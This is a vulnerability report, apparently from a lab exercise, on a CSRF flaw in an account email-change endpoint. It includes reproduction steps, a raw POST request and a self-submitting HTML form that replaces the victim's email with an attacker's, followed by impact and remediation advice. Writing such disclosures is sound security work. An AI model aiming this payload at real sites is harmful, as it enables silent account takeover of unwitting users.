## Title
CSRF Email Hijack - Silent Account Takeover

## Description
**Affected URL:** https://preferences.pwnedbox.site/

The account email update functionality is vulnerable to Cross-Site Request Forgery (CSRF). The application does not adequately verify whether an email change request was intentionally initiated by the authenticated user.

An attacker can host a crafted HTML page that automatically submits a request to `/index.php?action=settings` using the victim's authenticated session. This allows the attacker's chosen email address to replace the victim's registered email without the victim's explicit consent.

## Steps to Reproduce
1. Log in to the victim account and note the registered email address.
2. Identify the email update request using Burp Suite.
3. Create a CSRF HTML page containing an automatically submitted form targeting the email update endpoint.
4. Open the crafted HTML page in the victim's authenticated browser.
5. Visit Account Settings and verify that the registered email has changed.

## POC (Proof of Concept)
**Lab Address:** https://preferences.pwnedbox.site/

**Affected Endpoint:** `/index.php?action=settings`

**HTTP Method:** POST

**Vulnerable Parameter:** `new_email`

**Request:**
```http
POST /index.php?action=settings HTTP/2
Host: preferences.pwnedbox.site
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<victim-session>

new_email=youngbear59820%40patchsec.site
```

**CSRF PoC HTML:**
```html
<html>
<body>
<form action="https://preferences.pwnedbox.site/index.php?action=settings"
      method="POST">
    <input type="hidden" name="new_email"
           value="attacker@example.com">
    <input type="submit" value="Submit Request">
</form>
<script>
    document.forms[0].submit();
</script>
</body>
</html>
```

**Observed Result:**
- Original victim email: `goldenrobin86343@patchsec.site`
- Email after CSRF: `youngbear59820@patchsec.site`
- The victim's account settings displayed the attacker's chosen email address after the crafted request was submitted.

**Screenshot Evidence:**
1. Victim account dashboard displaying the original registered email.
<img width="1919" height="974" alt="image" src="https://github.com/user-attachments/assets/ca06c903-496f-4b10-9143-f9f43e990c14" />

2. Burp request showing the email update request and `new_email` parameter.
<img width="1919" height="1013" alt="image" src="https://github.com/user-attachments/assets/74ad01e9-4469-4dbc-917f-55dc293a2858" />

3. Burp CSRF PoC generator displaying the automatically submitted HTML form.
<img width="794" height="795" alt="image" src="https://github.com/user-attachments/assets/e74eabd2-a5c1-4aaf-866d-e5378b8a3ea7" />

4. Victim browser loading the generated CSRF PoC page.
<img width="1919" height="975" alt="image" src="https://github.com/user-attachments/assets/b98cd4c3-25aa-498a-91ad-949d91fcd8bc" />

5. Victim account settings showing the changed email address.
<img width="1912" height="981" alt="image" src="https://github.com/user-attachments/assets/98f5ccbc-c4de-4b5b-b2d4-f966dbe64fdb" />


## Impact
An attacker can change a victim's registered email address without their consent.

- Hijack the email address associated with an account.
- Potentially intercept account-related notifications and recovery emails.
- Potentially facilitate account takeover if the email address is used for password recovery and no additional verification is required.

## Remediation
1. Implement and validate anti-CSRF tokens for all state-changing requests.
2. Validate the `Origin` and `Referer` headers as additional CSRF protections.
3. Configure session cookies with the `SameSite` attribute.
4. Require the user's current password or additional verification before changing the registered email address.
5. Send a confirmation link to the new email address and notify the existing email address about the change.
